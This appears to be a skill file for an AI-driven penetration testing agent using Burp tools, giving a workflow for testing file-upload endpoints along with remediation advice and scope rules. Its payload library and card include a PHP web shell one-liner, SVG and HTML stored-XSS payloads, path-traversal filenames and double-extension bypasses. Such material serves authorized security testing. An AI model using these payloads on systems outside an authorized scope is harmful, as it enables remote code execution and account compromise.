---
skill: unrestricted-file-upload
name: Unrestricted File Upload Testing (Orchestrator)
version: 1.0.0
category: file
severity: critical
owasp: [A04:2021, A05:2021]
cwe: [CWE-434, CWE-436]
tags: [vapt, file, upload, orchestrator]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, upload_endpoints, test_user, allowed_extensions]
outputs: [findings.json, poc/, evidence/]
---

# Unrestricted File Upload (Orchestrator)

## Purpose
Entry point for file-upload testing — maps every upload surface,
classifies the protection model, and dispatches to specialists.

## Cross-references
- `76-malicious-file-upload` — orchestrator for extension + MIME bypass
- `77-file-extension-validation-bypass` — extension allowlist/denylist evasion
- `78-mime-type-validation-bypass` — Content-Type / magic-byte evasion
- `84-arbitrary-file-write` — write outside upload dir
- `86-zip-slip` — zip extraction bypass
- `87-insecure-file-permissions` — perms on uploaded files
- `88-sensitive-file-exposure` — uploaded file served publicly

## When to Use
- Any endpoint accepting multipart form data with a file.
- Avatar, attachment, document, media, import, CSV, config upload.
- API upload (`POST` with `file` field).
- S3 / cloud storage upload (presigned URL, direct PUT).
- Rich-text editors (image upload inside editor).

## Preconditions & Signals
- `Content-Type: multipart/form-data` accepted.
- Endpoint responds `200`/`201` with file URL, ID, or path.
- Uploaded file retrievable via URL.
- Response includes file metadata (`filename`, `size`, `content_type`).
- Error reveals validation rules (`only .jpg allowed`).

## Agent Workflow

### Phase 0 — Inventory
1. Enumerate upload endpoints via `get_proxy_history` + `get_sitemap`.
   Look for: `multipart/form-data`, `file=`, `upload`, `avatar`,
   `attachment`, `document`, `import`, `media`, `browse`.
2. Capture a normal upload request — note:
   - Field name (`file`, `attachment`, `image`, etc.)
   - Additional fields (`user_id`, `type`, `folder`, `name`)
   - Max size (via error)
   - Accepted types (via docs / error)
   - Response shape (URL, ID, path)
3. Fetch the uploaded file URL — confirm retrieval works.

### Phase 1 — Protection model
4. Classify the validation model:
   - **Extension denylist** (blocks `.php`, `.asp`, `.jsp`, `.exe`)
   - **Extension allowlist** (only `.jpg`, `.png`, `.pdf`)
   - **MIME type check** (header `Content-Type` only)
   - **Magic byte check** (actual file signature)
   - **Content inspection** (antivirus / sandbox)
   - **Filename sanitisation** (strip path, strip double extension)
   - **Storage policy** (upload dir non-executable, renamed files)
5. For each model, dispatch:
   - Extension denylist/allowlist → `77`
   - MIME type / magic bytes → `78`
   - Combined → `76`
   - Storage / execution → `84`, `88`

### Phase 2 — Malicious upload
6. `76-malicious-file-upload` — umbrella test.
7. `77-file-extension-validation-bypass` — extension techniques.
8. `78-mime-type-validation-bypass` — MIME / magic-byte techniques.

### Phase 3 — Escalation
9. `84-arbitrary-file-write` — can you write outside upload dir?
10. `86-zip-slip` — if upload extracts archives.
11. `88-sensitive-file-exposure` — is the uploaded file publicly
    readable? Is directory listing enabled?
12. `87-insecure-file-permissions` — file permissions / ownership.

### Phase 4 — Content handling
13. Image uploads: SVG XSS, EXIF metadata, thumbnail generation
    (ImageTragick / ImageMagick CVEs).
14. PDF uploads: JavaScript in PDF, embedded files, PDF-parser CVEs.
15. Office uploads: macros, DDE, OLE objects.
16. CSV uploads: formula injection (=, +, -, @).
17. XML uploads: XXE (cross-ref `01-xml-injection`).

### Phase 5 — Consolidate
18. Deduplicate findings.
19. Prioritise: critical = RCE; high = stored XSS via uploaded
    HTML/SVG; medium = arbitrary read / info leak.
20. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library (quick-reference)

**Baseline multipart upload**
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="test.txt"
Content-Type: text/plain

hello
------x--
```

**Check upload response**
```json
{"url": "https://target/uploads/test.txt", "id": "123", "path": "/files/test.txt"}
```
Fetch `url` → 200 with content = upload works.

**Probe file-type acceptance ladder**
```
.txt → .jpg → .png → .pdf → .svg → .html → .js → .php → .jsp → .asp → .exe → .zip
```

**Validation error fingerprinting**
```
"only .jpg allowed"
"invalid MIME type: text/html"
"file too large"
"invalid file signature"
"malicious content detected"
```

**SVG upload (XSS vector)**
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>alert(document.domain)</script>
</svg>
```

**HTML upload (stored XSS)**
```html
<html><body><script>alert(1)</script></body></html>
```

**Check if upload dir is web-accessible**
```
GET /uploads/test.txt → 200
GET /uploads/ → 403 or listing?
```

**Check if upload dir is executable**
```
Upload test.php → fetch test.php → 200?
If 200 with source → non-executable (safe).
If 200 with "hello" → executed (RCE).
```

**Filename path injection**
```
filename="../../evil.php"
filename="../evil.php"
filename="/etc/passwd"
filename="....//....//evil.php"
```

**Double extension**
```
filename="evil.php.jpg"
filename="evil.php.png"
filename="evil.jpg.php"
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Any non-image/PDF extension accepted | Upload validation missing/weak |
| PHP/JSP/ASP extension accepted | RCE risk (critical) |
| Uploaded file executable via web | RCE confirmed |
| Uploaded SVG with JS executes | Stored XSS |
| Uploaded HTML rendered as HTML | Stored XSS |
| Uploaded file publicly readable | Info exposure |
| Upload dir listing enabled | Enumeration |
| Filename path traversal works | Arbitrary write |

## False Positives
- Upload accepts any extension but stores outside webroot — check
  retrieval path.
- Upload accepts any extension but renames with random extension.
- Upload accepts any extension but scans with antivirus (may block
  malicious content but not extensions).
- WAF blocks probe.
- Upload endpoint is intentionally public (avatar service).

## Burp MCP Hooks
- `get_proxy_history` to capture upload requests and responses.
- `set_active_editor_contents` for building multipart bodies; reuse
  for Repeater.
- `send_http1_request` for each upload variation.
- `send_burp_collaborator` for OOB payloads (e.g., SVG loading external
  URL, XXE from SVG).
- `get_burp_collaborator_interactions` to confirm callbacks.

## Reporting
Endpoint, field name, technique, payload, retrieval path, impact
(RCE / stored XSS / info leak), CVSS.

## Remediation
- Allowlist by extension (specific, not category).
- Check magic bytes (file signature) — not just extension or MIME.
- Rename uploaded files with random name + correct extension.
- Store uploads outside webroot; serve via app with `Content-Type`
  and `Content-Disposition: attachment` when appropriate.
- Never execute uploaded files (disable `.htaccess` in upload dir,
  `php_flag engine off`).
- Content inspection (AV, sandbox for PDFs / office docs).
- Size limits.
- Remove EXIF metadata.
- Set `Content-Security-Policy: default-src 'none'; sandbox` on
  served files.
- Strip path from filename.
- Reject double extensions.
- Log uploads and downloads.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Do not upload malware / weaponised payloads to production.
- Use harmless proof (`id` output, canary, `alert(1)`).
- Do not leave uploaded files; clean up after.
- Do not attack the AV / sandbox with real malware.
- Log every request.

## References
- OWASP: "Unrestricted File Upload"
- CWE-434 / CWE-436
- PortSwigger: "File upload vulnerabilities"
- OWASP File Upload Cheat Sheet

## Card

```markdown
---
skill: unrestricted-file-upload
card: true
full: full/75-unrestricted-file-upload.md
severity: critical
---
# Unrestricted File Upload — Card

## Purpose
Orchestrator for file upload testing.

## Load when
- Any endpoint accepting multipart form data with a file
- Upload response returns URL / path / ID
- Rich-text editor with image upload

## Signals
- `Content-Type: multipart/form-data`
- `200`/`201` with `{"url":"..."}` or `{"id":...}`
- Fetch uploaded URL → 200

## Quick test (5 steps)
1. `POST /upload` with `.txt` → capture response URL.
2. Fetch URL → 200 confirms upload works.
3. Try `.php`, `.jsp`, `.asp`, `.svg`, `.html`, `.js` — note accept/reject.
4. Fetch uploaded file → is it served? Executed?
5. If `.php` served and executed → RCE confirmed.

## Top payloads
| Goal | Payload |
|---|---|
| PHP RCE | `shell.php` with `<?php system($_GET['c']); ?>` |
| SVG XSS | `<svg onload=alert(1)>` |
| HTML XSS | `<html><body><script>alert(1)</script>` |
| Path injection | `filename="../../evil.php"` |
| Double ext | `filename="evil.php.jpg"` |

## MCP tools
`get_proxy_history`, `send_http1_request` (multipart),
`set_active_editor_contents`, `send_burp_collaborator`.

## Confirmed when
- Malicious extension accepted AND file executable via HTTP
- SVG/HTML rendered as HTML → stored XSS
- Filename traversal writes outside upload dir

## Load full skill for
- Validation model classification
- Escalation to arbitrary write
- ImageTragick / EXIF / PDF parser attacks

## Cross-refs
- Extension bypass → `77` · MIME bypass → `78`
- Arbitrary write → `84` · Zip slip → `86`
- Permissions → `87` · Exposure → `88`
```